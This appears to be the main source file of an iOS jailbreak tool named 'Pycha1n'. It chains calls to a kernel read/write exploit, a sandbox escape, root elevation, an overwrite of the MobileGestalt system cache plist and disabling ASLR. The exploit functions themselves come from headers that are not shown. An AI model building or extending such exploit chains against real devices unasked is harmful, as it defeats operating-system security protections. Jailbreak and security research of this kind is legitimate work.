#import <Foundation/Foundation.h>
#import "kexploit.h"
#import "sandbox_escape.h"
#import "file.h"

int main(int argc, char *argv[]) {
    NSLog(@"[Pycha1n] Starting...");
    
    // 1. Kernel exploit
    NSLog(@"[1] Getting kernel r/w...");
    kexploit_opa334();
    
    // 2. Sandbox escape
    NSLog(@"[2] Escaping sandbox...");
    sandbox_escape(proc_self());
    
    // 3. Root
    NSLog(@"[3] Getting root...");
    sandbox_elevate_to_root(proc_self());
    
    // 4. Overwrite MobileGestalt
    NSLog(@"[4] Patching MobileGestalt...");
    overwrite_system_file(
        "/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches/com.apple.MobileGestalt.plist",
        "/var/mobile/Documents/goodJB/mg_patched_final.plist"
    );
    
    // 5. Disable ASLR
    NSLog(@"[5] Disabling ASLR...");
    disable_aslr();
    
    NSLog(@"[+] Pycha1n done! Reboot to activate.");
    return 0;
}
